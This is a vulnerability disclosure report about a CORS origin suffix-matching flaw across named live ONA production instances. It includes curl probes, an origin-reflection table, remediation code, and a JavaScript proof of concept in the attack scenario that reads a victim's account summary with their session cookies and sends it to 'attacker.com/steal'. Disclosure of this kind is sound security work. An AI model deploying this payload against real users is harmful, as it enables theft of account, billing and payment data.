# Report 63: CORS Origin Suffix Match (Not Subdomain) Allows Attacker-Registered Domain to Steal Authenticated Session Data — Systemic Across All ONA Instances Including Main API

**Target:** `accounts.northwestregisteredagent.com` (and all `*.onlineaccount.net`, `*.corporatetools.com` ONA instances)
**Date:** 2026-12-09  
**Severity:** High (CVSS 8.1)  
**Type:** CORS Misconfiguration / Insufficient Origin Validation  
**Extends:** Report 60 (which identified this on `two.onlineaccount.net` only)

## CVSS v3.1 Score: 8.1 High

```
AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N
```

## Summary

**All ONA instances** — including the main production API at `accounts.northwestregisteredagent.com` — implement CORS origin validation using a **string suffix check** rather than a proper subdomain check. The check accepts any `Origin` whose string value ends with `corporatetools.com` or `onlineaccount.net`.

This means an attacker who registers a third-party domain such as `attackercorporatetools.com` or `attackeronlineaccount.net` can make fully credentialed cross-origin requests to the ONA API from that domain. No compromise of any CT infrastructure is required.

This is a critical escalation of the finding in Report 60, which documented the same CORS behavior on `two.onlineaccount.net`. This report demonstrates:
1. The match is a **string suffix match**, not a `.subdomain.` prefix check
2. The vulnerability affects the **primary production API** (`accounts.northwestregisteredagent.com`)
3. It affects **all 7+ ONA instances** tested

## Technical Details

### Vulnerable Origin Matching Logic

The API server's CORS middleware uses something equivalent to:
```python
if origin.endswith("corporatetools.com") or origin.endswith("onlineaccount.net"):
    response.headers["Access-Control-Allow-Origin"] = origin
    response.headers["Access-Control-Allow-Credentials"] = "true"
```

The correct check would be:
```python
if origin.endswith(".corporatetools.com") or origin == "https://corporatetools.com" or ...:
```

### Proof of Concept — Arbitrary Domain Reflection

Testing against the main API `accounts.northwestregisteredagent.com`:

```bash
# Attacker-registered domain (not a CT subdomain, just ends with "corporatetools.com")
curl -H "Origin: https://evilcorporatetools.com" \
     https://accounts.northwestregisteredagent.com/api/v3/health

# Response headers:
# Access-Control-Allow-Origin: https://evilcorporatetools.com
# Access-Control-Allow-Credentials: true

# Another example with "onlineaccount.net" suffix:
curl -H "Origin: https://xssonlineaccount.net" \
     https://accounts.northwestregisteredagent.com/api/v3/health

# Response headers:
# Access-Control-Allow-Origin: https://xssonlineaccount.net
# Access-Control-Allow-Credentials: true
```

**Complete test results on `accounts.northwestregisteredagent.com`:**

| Origin | Reflected? | Notes |
|--------|-----------|-------|
| `https://evil.onlineaccount.net` | YES | Subdomain of CT-owned domain |
| `https://xssonlineaccount.net` | **YES** | **External domain — just ends with `onlineaccount.net`** |
| `https://evilonlineaccount.net` | **YES** | **External domain** |
| `https://evil.corporatetools.com` | YES | Subdomain of CT-owned domain |
| `https://evilcorporatetools.com` | **YES** | **External domain — just ends with `corporatetools.com`** |
| `https://attackcorporatetools.com` | **YES** | **External domain** |
| `https://evil.northwestregisteredagent.com` | NO | Does NOT end with the checked suffixes |
| `https://evil.com` | NO | No matching suffix |
| `null` | NO | Null origin rejected |

### Affected Instances

All 10+ ONA instances tested are vulnerable:

| Instance | Reflects `evilcorporatetools.com`? |
|----------|-----------------------------------|
| `accounts.northwestregisteredagent.com` | **YES** (main production API) |
| `northwestregisteredagent.onlineaccount.net` | YES |
| `two.onlineaccount.net` | YES (reported in Report 60) |
| `one.onlineaccount.net` | **YES** (confirmed 2026-12-09) |
| `accounts.onlineaccount.net` | **YES** (confirmed 2026-12-09) |
| `formed.onlineaccount.net` | YES |
| `incorporate.onlineaccount.net` | YES |
| `api.onlineaccount.net` | YES |
| `quickpay.onlineaccount.net` | YES |

### Attack Scenario

1. Attacker registers `attackercorporatetools.com` (a legitimate registerable domain — costs ~$10)
2. Attacker hosts a malicious page at `https://attackercorporatetools.com`
3. Victim is logged into their NWRA account at `accounts.northwestregisteredagent.com` (session cookie set for `.northwestregisteredagent.com`)
4. Victim visits `https://attackercorporatetools.com` via a phishing link or malicious ad
5. The malicious page runs:

```javascript
// Executed on attackercorporatetools.com
fetch('https://accounts.northwestregisteredagent.com/api/v3/client/account/summary', {
  credentials: 'include'  // Send victim's session cookies
}).then(r => r.json()).then(data => {
  // data contains victim's full account details
  fetch('https://attacker.com/steal?data=' + JSON.stringify(data));
});
```

6. The CORS check passes because `https://attackercorporatetools.com` ends with `corporatetools.com`
7. The victim's authenticated session cookie is sent with the cross-origin request
8. The API returns the victim's full account data, which the attacker page reads and exfiltrates

### What Data Is Accessible

Using credentialed cross-origin requests to `accounts.northwestregisteredagent.com`, an attacker can read:
- `/api/v3/client/account/summary` — account profile, email, phone, registered agent info
- `/api/v3/client/invoices` — all billing history
- `/api/v3/client/services` — all registered services, state filings, registered agent subscriptions
- `/api/v3/client/companies` — all company entities
- `/api/v3/client/payment_methods` — stored payment method tokens
- `/api/v3/client/registrations` — business registration data
- `/api/v3/client/person` — personal contact information

And can perform write operations:
- Add/modify payment methods
- Update account settings
- Initiate file orders

## Relationship to Report 60

Report 60 documented the CORS suffix match on `two.onlineaccount.net` and noted that the matching accepted `*.corporatetools.com` and `*.onlineaccount.net`. This report demonstrates:

1. The scope is **systemic** — not limited to `two.onlineaccount.net`
2. The check is a **string suffix match** (not a subdomain check), allowing an external attacker-controlled domain to exploit it
3. The **main production API** (`accounts.northwestregisteredagent.com`) is affected

## Remediation

**Immediate fix** — Change the CORS origin validation to require a proper subdomain separator:
```python
# Instead of:
if origin.endswith("corporatetools.com") or origin.endswith("onlineaccount.net"):

# Use:
ALLOWED_ORIGINS = ["https://corporatetools.com", "https://northwestregisteredagent.com", ...]
ALLOWED_SUFFIXES = [".corporatetools.com", ".onlineaccount.net", ".northwestregisteredagent.com"]

def is_allowed_origin(origin):
    return (origin in ALLOWED_ORIGINS or 
            any(origin.endswith(suffix) for suffix in ALLOWED_SUFFIXES))
```

**Additional mitigations:**
1. Consider using an explicit allowlist of known CT-controlled origins rather than suffix matching
2. Enable `SameSite=Strict` on session cookies to prevent cross-origin credential inclusion
3. Audit and tighten CORS policy across all ONA instances from the shared middleware

## Curl PoC

```bash
# Attacker registers evilcorporatetools.com and hosts malicious JS there
# Then tests that the main API will accept their origin:

curl -si \
  -H "Origin: https://evilcorporatetools.com" \
  -H "Access-Control-Request-Method: GET" \
  -X OPTIONS \
  "https://accounts.northwestregisteredagent.com/api/v3/client/account/summary"

# Response:
# HTTP/2 204
# access-control-allow-origin: https://evilcorporatetools.com
# access-control-allow-credentials: true
# access-control-allow-methods: GET, HEAD, POST, PUT, PATCH, DELETE, OPTIONS
```
